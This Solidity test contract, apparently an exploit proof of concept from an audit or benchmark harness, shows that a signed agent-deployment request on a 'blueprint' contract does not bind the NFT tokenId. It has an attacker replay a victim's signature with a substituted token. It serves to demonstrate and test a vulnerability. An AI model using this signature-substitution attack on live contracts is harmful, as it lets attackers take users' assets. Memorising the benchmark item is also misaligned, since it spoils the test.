// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 pid = keccak256("exploit-project-tokenid-substitution");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim intended tokenId 1; attacker substitutes tokenId 2.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            address(0),
            url,
            sig,
            2
        );

        bool ok = _bypass("substituteTokenId", address(blueprint), data);
        assertTrue(ok, "tokenId substitution failed");

        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "substituted tokenId not consumed");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 0, "intended tokenId unexpectedly consumed");
    }
}
